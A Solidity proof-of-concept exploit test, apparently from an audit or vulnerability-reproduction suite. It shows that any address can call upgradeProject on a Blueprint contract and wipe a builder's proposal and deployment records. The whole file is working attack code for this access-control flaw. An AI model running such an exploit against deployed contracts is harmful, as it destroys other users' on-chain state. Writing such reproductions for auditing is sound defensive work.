// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address builder = address(0xB0B);
        address attacker = address(0xBAD);
        _victim(builder);
        _attacker(attacker);
        _protocol(address(blueprint));

        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        vm.prank(builder);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url);
        require(reqId != bytes32(0), "setup failed");

        (, , bytes32[] memory idsBefore) = blueprint.getProjectInfo(projectId);
        assertGt(idsBefore.length, 0, "no deployment before");

        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, projectId);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 propIdAfter, bytes32[] memory idsAfter) = blueprint.getProjectInfo(projectId);
        assertEq(propIdAfter, bytes32(0), "proposal not reset");
        assertEq(idsAfter.length, 0, "deployment not reset");
    }
}
